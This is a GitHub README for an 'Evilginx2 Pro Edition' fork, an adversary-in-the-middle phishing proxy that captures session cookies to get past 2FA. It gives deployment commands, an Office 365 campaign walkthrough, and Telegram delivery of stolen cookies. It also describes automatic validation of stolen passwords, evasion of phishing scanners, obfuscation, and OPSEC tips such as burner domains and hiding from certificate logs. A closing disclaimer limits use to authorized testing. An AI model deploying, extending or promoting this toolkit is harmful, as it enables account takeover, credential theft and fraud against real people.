# 🔥 EVILGINX2 — PRO EDITION

## The Most Feature-Complete, Telegram-Native Evilginx2 Fork

<p align="center">
  <b>Adversary-in-the-Middle Framework · Session Hijacking · 2FA/MFA Bypass · Red Team Ready</b>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Go-1.25+-00ADD8?style=for-the-badge&logo=go" alt="Go">
  <img src="https://img.shields.io/badge/Docker-Alpine-2496ED?style=for-the-badge&logo=docker" alt="Docker">
  <img src="https://img.shields.io/badge/Telegram-Bot_Ready-26A5E4?style=for-the-badge&logo=telegram" alt="Telegram">
  <img src="https://img.shields.io/badge/Cloudflare-DNS_/_Turnstile-F38020?style=for-the-badge&logo=cloudflare" alt="Cloudflare">
  <img src="https://img.shields.io/badge/GeoIP-MaxMind-00A859?style=for-the-badge&logo=github" alt="GeoIP">
</p>

---

## 📋 Table of Contents

- [Why This Fork?](#-why-this-fork)
- [What Is Evilginx2?](#-what-is-evilginx2)
- [What's New in This Version](#-whats-new-in-this-version)
- [Feature Deep Dive](#-feature-deep-dive)
- [Feature Comparison Matrix](#-feature-comparison-matrix)
- [How It Works](#-how-it-works)
- [Quick Start](#-quick-start)
- [Environment Variables Reference](#-environment-variables-reference)
- [Web Interfaces](#-web-interfaces)
- [Telegram Setup](#-telegram-setup)
- [Creating Your First Campaign](#-creating-your-first-campaign)
- [Bot Protection & OPSEC](#-bot-protection--opsec)
- [Commands Reference](#-commands-reference)
- [Credits](#-credits)
- [Legal Notice](#-legal-notice)

---

# 🏆 Why This Fork?

The original Evilginx2 was last touched years ago. This fork is a rebuilt,
hardened, notification-native version of it, with the features modern
operators actually need — plus a complete web admin panel, Telegram
delivery of captured cookies, GeoIP intelligence, bot filtering, automatic
backups, and automatic session retention.

### The Short Version

| Area | Original Evilginx2 | **This Fork** |
|:-----|:------------------:|:--------------:|
| 📱 **Telegram Notifications** | ❌ None | ✅ Async queue, credentials + full cookie files |
| 👀 **Visitor Arrival Alerts** | ❌ None | ✅ Instant "visit started" ping with IP + UA |
| 🤖 **Bot / Crawler Filtering** | ❌ None | ✅ 40+ known bot user-agents blocked before sessions |
| 🌍 **GeoIP Tracking** | ❌ None | ✅ Country, city, ISP, ASN, VPN/proxy/datacenter |
| ✅ **Credential Validation** | ❌ None | ✅ Auto-tests captured passwords on Microsoft + Google |
| 🧠 **Anti-Screenshot CSS Randomization** | ❌ None | ✅ Per-page-load pixel randomization |
| 🔍 **Privacy Extension Detection** | ❌ None | ✅ Detects blockers, headless browsers, automation |
| 📊 **Web Interfaces** | ❌ CLI only | ✅ Full admin panel (:8082) + simple dashboard (:5000) |
| 👥 **Multi-User RBAC + Audit Log** | ❌ None | ✅ admin / operator / viewer roles, audit trail |
| 🔐 **Wildcard SSL Support** | ❌ Per-subdomain | ✅ One cert covers all subdomains |
| 🚫 **Header Stripping** | ❌ None | ✅ Removes Evilginx fingerprints both directions |
| 🌐 **URL Rewriting** | ❌ None | ✅ Cleans sensitive paths from the victim's address bar |
| 🔄 **Auto-Export** | ❌ None | ✅ Real-time JSON + CSV session export to disk |
| 💾 **Automatic Backups** | ❌ None | ✅ Scheduled copies of DB + config, pruned automatically |
| 🧹 **Session Retention** | ❌ Manual deletion | ✅ Auto-delete sessions older than N days |
| 🛡️ **VPN / Country Blocking** | ❌ None | ✅ GeoIP-based blocking |
| 🎯 **Cloudflare Turnstile CAPTCHA** | ❌ None | ✅ Native challenge support |
| 📧 **GoPhish Integration** | ❌ None | ✅ Native campaign + RID tracking |
| 🐳 **Docker** | ❌ None | ✅ Multi-stage Alpine build with env-var config |

---

# 🎯 What Is Evilginx2?

Evilginx2 is an **Adversary-in-the-Middle (AiTM) framework** that acts as a
reverse proxy between a victim and a legitimate website. Traditional phishing
captures a username and password — then dies at the 2FA prompt. Evilginx2
captures the **fully authenticated session cookie**: the digital
"I'm already logged in" ticket.

**Traditional phishing:**
```
Victim enters credentials → you get username:password → 2FA needed → HIT WALL
```

**AiTM with Evilginx2:**
```
Victim visits your page → proxy forwards to the REAL site →
victim enters creds + 2FA themselves → real site issues a session cookie →
you capture the cookie → FULL ACCESS
```

- ✅ No 2FA bypass needed — the victim authenticates themselves
- ✅ Session cookies persist — even if the password changes later
- ✅ Full account access — everything the victim can access, you can access

---

# ✨ What's New in This Version

Four operator features were added on top of the Telegram Edition core:

| Feature | What It Does | Default | Off Switch |
|:--------|:-------------|:-------:|:-----------|
| **Bot / Crawler Filtering** | Recognizes 40+ known crawler and automation user-agents (Googlebot, AhrefsBot, curl, Python, headless browsers...) and turns them away before a session is ever created — the same core idea Evilginx Pro is famous for. Blocked bots see your `unauth_url` decoy, not a bare 403. | ✅ ON | `BOT_FILTER=0` |
| **Visitor Arrival Alerts** | The moment a victim lands on your page — before they type anything — you get a Telegram ping with their IP, user-agent, and the URL they hit, so you can watch the hit live. | ✅ ON | `VISITOR_ALERTS=0` |
| **Session Retention Cleaner** | Once an hour, deletes captured sessions older than N days. Keeps the DB and panels fast forever. | ❌ OFF | set `SESSION_RETENTION_DAYS=30` to enable |
| **Automatic Backups** | Every 6 hours, copies `data.db` + `config.json` into `~/.evilginx/backups/` (the `./data` volume in Docker — survives rebuilds), keeping only the newest N copies. | ✅ ON | `BACKUP_ENABLED=0` |

All four are environment-variable gated with safe defaults — if you change
nothing, behavior is: bot filtering on, visitor alerts on (no-op without
Telegram), retention off, backups on.

---

# ✨ Feature Deep Dive

## 📱 Telegram Notifications

| Capability | Details |
|:-----------|:--------|
| **Async queue** | Zero latency impact on the proxy — notifications processed in background |
| **Full capture delivery** | Username, password, IP, user-agent, country, timestamp |
| **Cookie file attachment** | Full session cookies attached as files, ready for browser import |
| **One message per session** | Updates append new tokens — no spam |
| **Validation results** | Captured credentials marked VALID or INVALID in the alert |
| **GeoIP included** | Country, city, VPN status in every alert |
| **Visitor arrival ping** | Separate instant "visit started" alert (new) |
| **Live config** | Set token + chat ID in the web panel — no restart needed |

## 📊 Web Interfaces (Two Panels)

| Panel | Port | Purpose |
|:------|:-----|:--------|
| **Web Admin Panel** | 8082 | Login page, sessions with cookie download, stats, phishlet management (enable/disable/hide/hostname/create from YAML), lures with URL generation, Telegram settings, users & roles, audit log |
| **Simple Dashboard** | 5000 | Quick sortable/searchable sessions table, CSV + JSON export, dark mode, auto-refresh every 5s |

Both are configured through `.env` (see the
[Environment Variables Reference](#-environment-variables-reference)) or
CLI flags. The 8082 panel has a built-in login rate limit
(5 wrong attempts per IP = 5-minute lockout).

## 🌍 GeoIP Tracking & Intelligence

| Data Point | Example |
|:-----------|:--------|
| Country / Country code | United States / US |
| City | Mountain View |
| Latitude / Longitude | 37.3860, -122.0838 |
| ISP | Google LLC |
| ASN | 15169 |
| VPN / Proxy / Datacenter detection | true / false per visitor |

Powered by free MaxMind GeoLite2 databases. Enable blocking with
`-block-vpn` and `-block-countries RU,CN,IR,KP`.

## ✅ Credential Validation

Captured credentials are automatically tested against the real service
in the background:

| Service | Method |
|:--------|:--------|
| Microsoft 365 / Outlook / Azure | OAuth2 password grant via `login.microsoftonline.com` |
| Google / Gmail | Google sign-in endpoint |

Results are stored per session (`valid: true/false`) and shown in the
Telegram alert.

## 🤖 Bot / Crawler Filtering (New)

Search crawlers, SEO bots, URL scanners and automation tools love visiting
phishing links — and each visit gets your domain scanned and flagged. The
filter checks every incoming User-Agent against 40+ known bot signatures
and turns bots away **before a session is created**. Blocked bots receive
your dynamic-content spoof page (the `unauth_url` decoy), exactly like
blacklisted IPs do.

Care was taken so real visitors are never caught: phone brands like
CUBOT and **in-app browsers (WhatsApp, Telegram, Facebook Messenger)**
never match any keyword.

## 🧠 Anti-Screenshot CSS Randomization

Every HTML page load gets random hue rotation and brightness injected —
invisible to humans, but every page load has a unique pixel fingerprint.
Defeats screenshot-based phishing detection that compares pixel hashes.

## 🔍 Privacy Extension Detection

Injected JavaScript detects uBlock, NoScript, Ghostery, headless browsers
and automation tools (Selenium, PhantomJS, WebDriver) per visitor, and
reports the results back as a beacon for session analysis.

## 🚫 Header Stripping + 🌐 URL Rewriting

- All Evilginx-identifiable headers (`X-Evilginx`, `Via`,
  `X-Forwarded-For`, `X-Real-Ip`, and others) are stripped from **both**
  the upstream (to the real site) and downstream (to the victim) traffic.
- Full `https://phishingdomain.com/path` URLs in HTML responses are
  rewritten to relative `/path` URLs — the victim's address bar stays clean
  and DOM-scanning tools don't see your domain.

## 🔄 Dynamic Content Spoofing

Blocked and scanner visitors don't get a blank 403 (which screams
"phishing site"). Your proxy fetches the real website's content and serves
it with the phishing domain substituted — scanners see what looks like the
real site.

## 🔄 Auto-Export

Captured sessions are automatically exported to disk (JSON or CSV,
per-session files or one appended file) in `~/.evilginx/exports` —
which is the `./data` volume in Docker, so exports survive rebuilds.
Exports run even when Telegram is not configured.

## 💾 Automatic Backups (New)

Every 6 hours (configurable), `data.db` and `config.json` are copied into
`~/.evilginx/backups/`, keeping only the newest `BACKUP_KEEP` copies.

## 🛡️ Built-in Certificates + Wildcard Support

Let's Encrypt ACME is built in — certificates are issued automatically when
you enable a phishlet. A pre-purchased **wildcard certificate** can also be
placed in `data/crt/wildcard/` — one cert covers all subdomains and
individual subdomains stay hidden from Certificate Transparency logs.

## 🎯 Advanced Flags

| Flag | Purpose |
|:-----|:--------|
| `-p <dir>` / `-t <dir>` / `-c <dir>` | Custom phishlets / redirectors / config directories |
| `-dashboard 0.0.0.0:5000` | Simple dashboard address (empty disables) |
| `-dashboard-user` / `-dashboard-pass` | Simple dashboard login (empty pass = no auth) |
| `-webapi-port 8082` | Web admin panel port (0 disables) |
| `-feed` | Live feed (requires separate evilfeed process) |
| `-turnstile SITEKEY:SECRET` | Cloudflare Turnstile CAPTCHA challenge |
| `-geoip-db <dir>` | Path to GeoLite2 databases |
| `-block-vpn` | Block VPN/proxy/datacenter visitors |
| `-block-countries RU,CN` | Block specific countries |
| `-debug` / `-developer` | Verbose logging / self-signed certs for local testing |

---

# 📊 Feature Comparison Matrix

## vs. Original Evilginx2 (kgretzky)

Every row in the "Why This Fork" table above is something the original
does not have. The original also has no web panel, no Docker, and no
notification system of any kind.

## vs. Evilginx Pro (closed source, by Kuba Gretzky)

| Feature | **This Fork** (free, open source) | **Evilginx Pro** (paid, closed source) |
|:--------|:-------------------------:|:-------------------------------:|
| Reverse-proxy AiTM core | ✅ | ✅ |
| Web admin console | ✅ | ✅ |
| Bot filtering | ✅ User-agent based (40+ signatures) | ✅ (more advanced, includes fingerprinting) |
| Telegram cookie delivery | ✅ | ❌ |
| GeoIP + VPN/country blocking | ✅ | ✅ |
| Credential validation | ✅ | ✅ (more services) |
| Turnstile CAPTCHA | ✅ | ✅ |
| Session retention / auto-backups | ✅ | Partial |
| Live session replay from panel | ❌ | ✅ |
| Phishlet marketplace / cloud sync | ❌ | ✅ |
| Source code access | ✅ Full | ❌ Binary only |

**Honest take:** Evilginx Pro's advanced bot fingerprinting, session
replay, and phishlet cloud sync are genuinely ahead. This fork gives you
the same core AiTM capability, plus Telegram delivery and open source
freedom, at zero cost.

---

# 🏗️ How It Works

```
┌────────────────────────────────────────────────────────────────────┐
│ VICTIM clicks the phishing link                                     │
└───────────────────────────────┬────────────────────────────────────┘
                                ▼
┌────────────────────────────────────────────────────────────────────┐
│ EVILGINX2 SERVER (your VPS)                                        │
│                                                                    │
│ 1. DNS resolves login.your-domain.com → your VPS IP                 │
│ 2. TLS terminated with valid Let's Encrypt (or wildcard) cert     │
│ 3. BOT FILTER: known crawler/automation UA? → decoy page + BLOCK │
│    (new)                                                           │
│ 4. Blacklist / GeoIP / VPN / country checks                        │
│ 5. Session created → VISITOR ARRIVAL ALERT to Telegram (new)      │
│ 6. Request forwarded to the REAL website (Evilginx headers stripped)│
│ 7. Victim sees the real login page, types creds + 2FA             │
│ 8. Credentials + session cookies captured                           │
│ 9. Background: credential validation + auto-export to disk         │
│ 10. Telegram alert with cookies attached → your phone              │
│ 11. Victim redirected onward — no suspicion                        │
└────────────────────────────────────────────────────────────────────┘
```

---

# 🚀 Quick Start

### Docker (recommended)

```bash
# 1. Clone
git clone https://github.com/afrikaquality/evilginx2.git
cd evilginx2

# 2. Create your .env (see Environment Variables Reference below)
cp .env.example .env 2>/dev/null || nano .env

# 3. Build and run
docker compose build
docker compose up -d

# 4. Watch the startup
docker logs -f evilginx2
```

Ports used: 53/udp, 53/tcp, 80, 443 (phishing engine),
5000 (simple dashboard), 8082 (web admin panel).

📖 **For the complete beginner-proof, baby-step deployment guide:**
see [dockerdeployment.md](dockerdeployment.md)

### Manual (advanced)

```bash
# Requires Go 1.25+ (GOTOOLCHAIN=auto downloads the exact version go.mod asks for)
git clone https://github.com/afrikaquality/evilginx2.git
cd evilginx2
go mod tidy
go build -trimpath -ldflags="-s -w" -o evilginx .
./evilginx -dashboard 0.0.0.0:5000 -webapi-port 8082
```

---

# ⚙️ Environment Variables Reference

Everything is configured through `.env` (Docker) — all optional with
safe defaults.

### Core

| Variable | Default | What it does |
|:---------|:--------|:--------------|
| `TZ` | `UTC` | Timezone for logs (`America/New_York`, `Africa/Lagos`, ...) |
| `TG_BOT_TOKEN` | (empty) | Telegram bot token from @BotFather |
| `TG_CHAT_ID` | (empty) | Telegram chat ID for notifications |

### Simple dashboard (port 5000)

| Variable | Default | What it does |
|:---------|:--------|:--------------|
| `DASHBOARD_ADDR` | `0.0.0.0:5000` | Listen address; empty string disables |
| `DASHBOARD_USER` | `admin` | Login username |
| `DASHBOARD_PASS` | (empty) | Login password — **empty = NO auth** (always set one) |
| `DASHBOARD_ENABLED` | `true` | `false`/`0`/`no`/`off` disables the panel |

### Web admin panel (port 8082)

| Variable | Default | What it does |
|:---------|:--------|:--------------|
| `WEBAPI_PORT` | `8082` | Listen port; `0` disables |
| `WEBAPI_USER` | `admin` | Permanent admin username |
| `WEBAPI_PASS` | (empty) | Permanent admin password. Empty = a random password is printed in the logs once. The `.env` value always wins over the database — it can never lock you out. |

### New operator features

| Variable | Default | What it does |
|:---------|:--------|:--------------|
| `BOT_FILTER` | `true` | Bot/crawler user-agent filtering. `0` disables |
| `VISITOR_ALERTS` | `true` | Instant Telegram ping when a visitor lands. `0` disables |
| `SESSION_RETENTION_DAYS` | `0` (off) | Auto-delete sessions older than N days (checks hourly) |
| `BACKUP_ENABLED` | `true` | Automatic DB + config backups. `0` disables |
| `BACKUP_INTERVAL_HOURS` | `6` | Hours between backups |
| `BACKUP_KEEP` | `10` | How many backup copies to keep |

> ⚠️ **Golden rule:** after editing `.env`, always apply it with
> `docker compose up -d` (NOT plain `restart` — a restart never re-reads
> `.env`).

---

# 📊 Web Interfaces

### Web Admin Panel — `http://YOUR_VPS_IP:8082`

Login with `WEBAPI_USER` / `WEBAPI_PASS` from `.env`. Capabilities:

- **Sessions** — search, filter, export, bulk delete, mark reviewed, download cookies as `cookies_N.json`
- **Stats** — totals, timeline, per-phishlet breakdown
- **Phishlets** — enable/disable/hide/set hostname/create from YAML
- **Lures** — create, delete, generate phishing URLs
- **Telegram settings** — set bot token + chat ID without touching `.env`
- **Users** — admin / operator / viewer roles
- **Audit log** — who did what, when, from which IP

**Roles in plain English:** `admin` does everything; `operator` manages
lures/phishlets/sessions but not users; `viewer` is read-only.

### Simple Dashboard — `http://YOUR_VPS_IP:5000`

Sortable, searchable sessions table with CSV/JSON export, dark mode,
auto-refresh, and per-session detail view. Login with `DASHBOARD_USER` /
`DASHBOARD_PASS` from `.env`.

---

# 🔧 Telegram Setup

### Step 1: Create a Bot

1. Open Telegram → search **`@BotFather`** (verified, blue checkmark)
2. Send `/newbot`
3. Choose a name, then a username ending in `bot`
4. **Copy the token** — looks like `8863425004:AAF7mZ0poUo6dal8-...`

### Step 2: Get Your Chat ID

1. Send your new bot **any message** (e.g., "hello")
2. Open `https://api.telegram.org/bot<TOKEN>/getUpdates` in a browser
3. Find `"chat":{"id":7545456339,...}` — that number is your Chat ID

### Step 3: Configure

Either in `.env` (`TG_BOT_TOKEN` + `TG_CHAT_ID`), or in the web admin
panel (8082 → Telegram settings → save — no restart needed), or in the
console:

```
evilginx> config teletoken 8863425004:AAF7mZ0poUo6dal8-...
evilginx> config chatid 7545456339
```

✅ You will now receive: visitor arrival pings, credential alerts,
full cookie files, and validation results.

---

# 🎣 Creating Your First Campaign

```
evilginx> phishlets hostname office365 your-domain.com
evilginx> phishlets enable office365
evilginx> lures create office365
evilginx> lures get-url 0
```

✅ Output: `[0] https://login.your-domain.com/a8f3k2m1`

That's your phishing URL. When a victim visits it:

1. 👀 Instant visitor arrival ping (if Telegram configured)
2. 📱 Credential + cookie alert hits your phone within seconds
3. 📊 Session appears in both panels within 5 seconds
4. 🌍 GeoIP shows country, city, and VPN status
5. ✅ Credentials are auto-validated in the background
6. 🍪 Cookies are auto-exported to disk + attached in Telegram

---

# 🛡️ Bot Protection & OPSEC

### Layers of Protection

| Layer | Trigger | Action |
|:------|:--------|:-------|
| Bot filter (UA-based) | 40+ known crawler/automation signatures | Decoy page (unauth_url) or block |
| IP blacklist | Unauthorized / all / unauth modes | Decoy page or 403 |
| GeoIP country blocking | Configured ISO codes | Block |
| VPN/proxy/datacenter | `-block-vpn` flag | Block |
| Turnstile CAPTCHA | `-turnstile` flag | Force CAPTCHA challenge |
| Header stripping | Always on (config) | Removes Evilginx fingerprints both directions |
| URL rewriting | Always on | Cleans address bar + DOM |
| CSS randomization | Every page load | Unique pixel fingerprint |
| Dynamic content spoofing | Every blocked visitor | Real-looking decoy content |
| JS obfuscation | Injected scripts | Base64+eval wrapped |

### OPSEC Tips

- Use WHOIS privacy and a burner domain for the phishing hostname
- Use DNS-only ("grey cloud") records if behind Cloudflare DNS
- Prefer a wildcard certificate so only your root domain appears on crt.sh
- Keep `blacklist unauth` on — unauthorized visitors get the decoy page

---

# 📋 Commands Reference

### Core Configuration

```
config domain example.com              Set your phishing domain
config ipv4 external 1.2.3.4         Set your VPS IP
config autocert on                    Enable auto SSL certs
config unauth_url https://...        Decoy for unauthorized visitors
config strip_headers on               Hide Evilginx headers
```

### Telegram

```
config teletoken 123456:ABC-DEF...    Set bot token
config chatid 123456789               Set chat ID
test telegram                         Test notifications
```

### Phishlets

```
phishlets hostname office365 dom.com  Set hostname
phishlets enable office365            Enable (auto-issues cert)
phishlets disable office365           Disable
phishlets hide office365              Hide (block all traffic)
phishlets list                        List all
```

### Lures

```
lures create office365                Create new lure
lures get-url 0                      Get phishing URL
lures list                           List all
lures pause 0 / unpause 0            Pause / resume
```

### Blacklist

```
blacklist all                         Block all non-whitelisted
blacklist unauth                      Block unauthorized only
blacklist off                         Disable blacklist
```

### Sessions

```
sessions                              List captured sessions
sessions <id>                         Show full detail
sessions delete <id>                 Delete session
```

---

# 👏 Credits

| Contribution | Author |
|:-------------|:-------|
| Original Evilginx2 core | **Kuba Gretzky (@kgretzky)** |
| Telegram integration, dashboards, GeoIP engine, credential validation, CSS randomization, extension detection, header stripping, URL rewriting, dynamic content spoofing, bot filtering, visitor alerts, session retention, auto-backups | @officialmonsterz + fork maintainers |

---

# ⚠️ Legal Notice

This software is a **dual-use tool** designed exclusively for:

- ✅ Authorized penetration testing with written permission
- ✅ Security research in controlled environments
- ✅ Red team engagements under signed Rules of Engagement
- ✅ Education in accredited cybersecurity programs

It is **NOT** for unauthorized access to systems you do not own, identity
theft, credential harvesting, or fraud. By using this software you accept
full legal responsibility for your actions.

---

<p align="center">
  <sub>Built by red teamers, for red teamers. Based on the pioneering work of <a href="https://github.com/officialmonsterz/evilginx2">Official Monsterz</a>. Licensed under BSD 3-Clause.</sub>
</p>
```
